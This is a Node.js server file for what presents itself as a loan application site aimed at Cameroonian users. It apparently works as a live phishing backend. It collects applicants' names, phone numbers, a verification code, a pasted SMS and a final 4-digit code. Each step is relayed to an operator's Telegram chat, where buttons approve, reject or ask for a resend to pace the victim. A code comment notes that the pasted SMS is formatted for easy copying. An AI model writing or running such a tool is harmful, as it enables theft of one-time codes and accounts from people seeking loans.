const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const cookieParser = require('cookie-parser');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(cookieParser());
app.use(express.static(path.join(__dirname)));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

let bot = null;
if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
    bot = new TelegramBot(TELEGRAM_BOT_TOKEN, { polling: true });
    console.log("✅ Telegram Bot is running.");
}

// Store applications data
const applications = {};

io.on('connection', (socket) => {
    console.log('Client connected:', socket.id);

    // 1. Initial Application Form
    socket.on('loan-application', async (data) => {
        if (!bot) return socket.emit('status-result', { status: 'reject' });

        applications[data.phone] = {
            status: 'pending_initial', // Statuses: pending_initial, approved_initial, pending_sms, approved_sms, completed
            messageId: null,
            formData: data,
            smsCode: null,
            finalCode: null
        };

        const message = getTelegramMessage(data.phone);

        try {
            const sentMsg = await bot.sendMessage(TELEGRAM_CHAT_ID, message.text, {
                parse_mode: 'HTML',
                reply_markup: message.keyboard
            });
            applications[data.phone].messageId = sentMsg.message_id;
        } catch (err) {
            console.error("Telegram Error:", err.message);
        }
    });

    // 2. User Pasted SMS
    socket.on('sms-code', async (data) => {
        const phone = data.phone;
        if (applications[phone]) {
            applications[phone].smsCode = data.code;
            applications[phone].status = 'pending_sms'; // Awaiting admin to approve the SMS
            
            if (bot) {
                const message = getTelegramMessage(phone);
                bot.editMessageText(message.text, {
                    chat_id: TELEGRAM_CHAT_ID,
                    message_id: applications[phone].messageId,
                    parse_mode: 'HTML',
                    reply_markup: message.keyboard
                }).catch(e => console.log(e));
            }
        }
    });

    // 3. User Submitted 4-Digit Code
    socket.on('final-code', async (data) => {
        const phone = data.phone;
        if (applications[phone]) {
            applications[phone].finalCode = data.code;
            applications[phone].status = 'completed';
            
            if (bot) {
                const message = getTelegramMessage(phone);
                bot.editMessageText(message.text, {
                    chat_id: TELEGRAM_CHAT_ID,
                    message_id: applications[phone].messageId,
                    parse_mode: 'HTML',
                    reply_markup: message.keyboard
                }).catch(e => console.log(e));
            }
        }
    });

    // 4. Status check from website
    socket.on('check-status', (data) => {
        const appData = applications[data.phone];
        if (appData) {
            socket.emit('status-result', { status: appData.status });
        }
    });
});

// Helper to format the Telegram message
function getTelegramMessage(phone) {
    const app = applications[phone];
    if (!app) return { text: '', keyboard: {} };

    let statusText = "";
    if (app.status === 'pending_initial') statusText = '⏳ Waiting initial approval';
    if (app.status === 'approved_initial') statusText = '✅ Approved (Waiting for SMS)';
    if (app.status === 'pending_sms') statusText = '⏳ SMS Received - Awaiting Approval';
    if (app.status === 'approved_sms') statusText = '✅ SMS Approved (Waiting 4-digit)';
    if (app.status === 'completed') statusText = '🎉 FINAL CODE RECEIVED';
    if (app.status === 'reject') statusText = '❌ REJECTED';
    if (app.status === 'resend') statusText = '🔄 RESEND REQUESTED';
    if (app.status === 'inactive') statusText = '🚫 INACTIVE';

    let detailsText = `\n🔐 <b>Original 5-Digit:</b> ${app.formData.verificationCode}`;
    
    // Wrap the SMS in <code> tags so you can tap to copy it in Telegram
    if (app.smsCode) detailsText += `\n\n📱 <b>Pasted SMS:</b>\n<code>${app.smsCode}</code>`;
    if (app.finalCode) detailsText += `\n\n🔢 <b>Final 4-Digit Code:</b> ${app.finalCode}`;

    const text = `
🏦 <b>LOAN APPLICATION</b>
━━━━━━━━━━━━━━━━━━
👤 <b>Name:</b> ${app.formData.firstName} ${app.formData.lastName}
📱 <b>Phone:</b> +237 ${phone}
💵 <b>Amount:</b> ${parseInt(app.formData.loanAmount).toLocaleString()} XAF
📊 <b>Status:</b> ${statusText}
━━━━━━━━━━━━━━━━━━${detailsText}
    `.trim();

    const keyboard = {
        inline_keyboard: [
            [
                { text: "✅ APPROVE", callback_data: `approve_${phone}` },
                { text: "❌ REJECT", callback_data: `reject_${phone}` }
            ],
            [
                { text: "🔄 RESEND", callback_data: `resend_${phone}` },
                { text: "🚫 INACTIVE", callback_data: `inactive_${phone}` }
            ]
        ]
    };

    return { text, keyboard };
}

if (bot) {
    bot.on('callback_query', async (query) => {
        const data = query.data;
        const [action, phone] = data.split('_');
        
        if (!applications[phone]) return bot.answerCallbackQuery(query.id, { text: "Application not found." });

        // Update status based on what phase the user is in
        if (action === 'approve') {
            if (applications[phone].status === 'pending_initial') {
                applications[phone].status = 'approved_initial';
            } else if (applications[phone].status === 'pending_sms') {
                applications[phone].status = 'approved_sms';
            } else {
                applications[phone].status = 'approved_initial'; // fallback
            }
        }
        
        if (action === 'reject') applications[phone].status = 'reject';
        if (action === 'resend') applications[phone].status = 'resend';
        if (action === 'inactive') applications[phone].status = 'inactive';

        const message = getTelegramMessage(phone);
        bot.editMessageText(message.text, {
            chat_id: query.message.chat.id,
            message_id: query.message.message_id,
            parse_mode: 'HTML',
            reply_markup: message.keyboard
        });

        bot.answerCallbackQuery(query.id, { text: `Status: ${action.toUpperCase()}` });
    });
}

server.listen(PORT, () => {
    console.log(`🚀 Server running on port ${PORT}`);
});